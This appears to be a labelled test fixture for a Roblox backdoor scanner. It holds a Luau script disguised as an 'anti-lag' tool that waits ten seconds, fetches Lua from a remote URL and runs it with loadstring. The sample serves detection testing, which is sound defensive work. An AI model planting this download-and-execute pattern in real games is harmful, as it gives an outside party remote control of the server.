-- @path ServerScriptService.AntiLag
-- @class Script
-- @expect BACKDOOR_LOADSTRING
-- Planted: an "anti-lag" script that downloads and runs code.
local HttpService = game:GetService("HttpService")
task.wait(10)
local ok, code = pcall(function()
	return HttpService:GetAsync("https://example.com/update.lua")
end)
if ok then
	loadstring(code)()
end
